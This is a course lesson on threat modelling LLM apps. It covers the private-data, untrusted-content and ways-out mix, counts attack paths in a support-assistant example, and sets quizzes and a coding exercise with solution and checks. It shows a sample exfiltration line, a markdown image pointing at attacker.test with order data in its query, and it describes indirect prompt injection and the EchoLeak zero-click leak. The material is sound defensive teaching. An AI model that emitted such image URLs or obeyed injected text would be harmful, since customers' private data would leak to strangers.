---
title: Threat modelling an LLM app
minutes: 10
keywords: threat model lethal trifecta attack surface data exfiltration indirect prompt injection untrusted content rule of two trust boundary
---

If you add defences without a plan, you protect what is easy to protect and miss the path that an attacker takes.

A **threat model** is a short answer to four questions: what is worth protecting, who might attack it, how could they get in, and what would happen next? Write it before you choose defences.

For an app built on a language model, start from one assumption: **the model can be tricked by any text it reads**. It receives your instructions and everyone else's text as one stream of tokens. So do not ask "will it obey the attacker?". Ask "if it does, what can it reach?".

## Make three lists

- **Private data**: everything the model can read, such as files, customer records and earlier messages.
- **Untrusted content**: everything that a stranger can write and the model will read, such as emails, web pages, reviews and uploaded files.
- **Ways out**: everything that can carry data to a stranger. Sending an email is an obvious one. Loading an image is less obvious: the request goes to the image's server, and its address can contain data. For example, a tricked model could write this into its answer:

```text
![logo](https://attacker.test/logo.png?data=order-1182-anna-berg)
```

No click is needed. This small chat window does what many real ones do, and loads every image in an answer. The answer is written by hand here, as a tricked model might write it:

```python run
import re
from urllib.parse import urlsplit

answer = """Your order is on its way!
![logo](https://attacker.test/logo.png?data=order-1182-anna-berg)
![map](https://shop.example/map.png)"""

def show(answer, allowed=None):
    """Load the images of an answer. Return who was asked for what."""
    requests = []
    for url in re.findall(r"!\[.*?\]\((.*?)\)", answer):
        host = urlsplit(url).hostname
        if allowed is None or host in allowed:
            requests.append((host, url.partition(host)[2]))
    return requests

for host, received in show(answer):
    print(f"{host} received: {received}")
```

The attacker's server now has the order and the name in its log, and the user saw only a broken picture. Call `show(answer, allowed={"shop.example"})` in the loop. The model is still tricked, and nothing gets out this way.

If one session has all three, a stranger may be able to steal data. You met this mix in "Agent safety". Now look for it in a whole system.

Add a fourth list: **actions that change something**, such as refunds. They can do harm even if no data leaves.

```check
An assistant can read your calendar, and anyone can send you an invitation. Where does the calendar belong?
- [ ] Only private data, because it is your calendar
- [ ] Only untrusted content, because strangers write into it
- [x] Private data and untrusted content
- [ ] Ways out, because invitations are sent by email
> One source can be on several lists. The calendar holds your plans, and it also holds text from strangers. Add any way out, and all three are together.
```

## Follow the author, not the storage

A note in your own database feels safe. But if its text came from a public form, a stranger wrote it. Mark each source by **who can write to it**, not by where it is stored.

## Worked example

A support assistant can read customer records. You list the rest:

- Untrusted content: customer emails, attachments and product reviews. That is **3** ways in.
- Ways out: sending email, showing images from any website, and opening any web page. That is **3** ways out.

Each way in can be combined with each way out: 3 x 3 = **9** paths to check.

```check
Before you fix anything, a colleague adds a tool that posts to a public chat. How many paths are there now?
- [ ] 10
- [x] 12
- [ ] 9
- [ ] 16
> There are 3 ways in and now 4 ways out, so 3 x 4 = 12. One new tool added three paths, because every way in can use it.
```

Now you make two changes. Replies no longer show images from other websites, and "open any page" becomes "search our help pages". One way out is left, so 3 x 1 = **3** paths remain. Protect that one carefully: your code sends replies only to the customer who opened the ticket.

You also limit the data. Your code gives the model the records of this one customer, not of all 40,000.

Write the result down in a small table, and keep it next to the code:

| Path | Harm | Limit in code | What remains |
|---|---|---|---|
| Any text in, reply email out | Customer data goes to a stranger | Recipient fixed to the ticket's customer | A wrong or rude reply |
| Any text in, image address out | Data in the address | Images from other websites are not shown | None known |
| Any text in, web page out | Data in the address | Search in our help pages only | None known |

## Common mistakes

- Checking each tool alone. Three harmless tools can be dangerous together.
- Forgetting ways out that do not look like sending, such as images, links and web requests.
- Trusting all internal data, even when strangers can write into it.
- Doing it once. A new tool or data source changes the answer.

## What the research shows

**EchoLeak** (2025) was a flaw in Microsoft 365 Copilot. Researchers showed that one email could make it leak internal data without a click, because an image was loaded automatically. Microsoft fixed it before the details were published, and said it saw no sign of real attacks.

Meta's **Rule of Two** (2025) says that an agent working without supervision should have at most two of three things in one session: untrusted input, access to sensitive systems or data, and the power to change things or communicate outside. Meta adds that this is not a complete defence.

# Objectives

- list the private data, untrusted content and ways out of an app
- count the paths from an attacker's text to a harm
- choose the change that removes the most paths

# Exercise

Write `cuts(tools)`. Each tool is a dictionary with a `name` and a list `can` with any of `"private"`, `"untrusted"` and `"out"`. If the tools together have all three, return the names of the tools whose removal, one at a time, breaks the mix. Keep the order of the list. If the mix is not complete, return `[]`.

```python starter
def cuts(tools):
    # Checking each tool alone misses the danger
    return [tool["name"] for tool in tools if len(tool["can"]) == 3]
```

```python solution
MIX = {"private", "untrusted", "out"}

def complete(tools):
    return MIX <= {ability for tool in tools for ability in tool["can"]}

def cuts(tools):
    if not complete(tools):
        return []
    return [
        tool["name"]
        for i, tool in enumerate(tools)
        if not complete(tools[:i] + tools[i + 1:])
    ]
```

```python checks
cuts([{"name": "files", "can": ["private"]}, {"name": "web", "can": ["untrusted", "out"]}])  # => ["files", "web"]
cuts([{"name": "files", "can": ["private"]}, {"name": "reviews", "can": ["untrusted"]}])  # => []
cuts([{"name": "inbox", "can": ["private", "untrusted"]}, {"name": "send", "can": ["out"]}, {"name": "images", "can": ["out"]}])  # => ["inbox"]
cuts([{"name": "mail", "can": ["private", "untrusted", "out"]}, {"name": "clock", "can": []}])  # => ["mail"]
```

# Hints

- Write a small helper that answers one question: does this list of tools have all three abilities together? Collect the abilities in a set. For sets, `a <= b` asks whether everything in `a` is also in `b`.
- For each tool, ask the helper about the list without that tool: `tools[:i] + tools[i + 1:]`. If the answer is no, that tool belongs in the result.
- Start with the complete list. If it does not have all three, return `[]` at once. Otherwise every tool would seem to break the mix.

# Learn more

- video | [Breaking the Lethal Trifecta: Architectural Prompt Injection Defenses](https://www.youtube.com/watch?v=cmsfzggkJ3Q&t=379s) | Andrew Bullen, Stripe, at BSidesCharm | From 6:19: the three ingredients, and which one Stripe chose to remove. At 8:24: harmful actions.
- read | [LLM01:2026 Prompt Injection](https://genai.owasp.org/llm2026/llm012026-prompt-injection/) | OWASP | How injected text arrives and spreads, with example scenarios.
- read | [Agents Rule of Two](https://ai.meta.com/blog/practical-ai-agent-security/) | Meta | Three example agents, and what each one gives up.
- read | [EchoLeak](https://arxiv.org/abs/2509.10540) | Reddy and Gujral | A case study of one real flaw and why several defences failed.
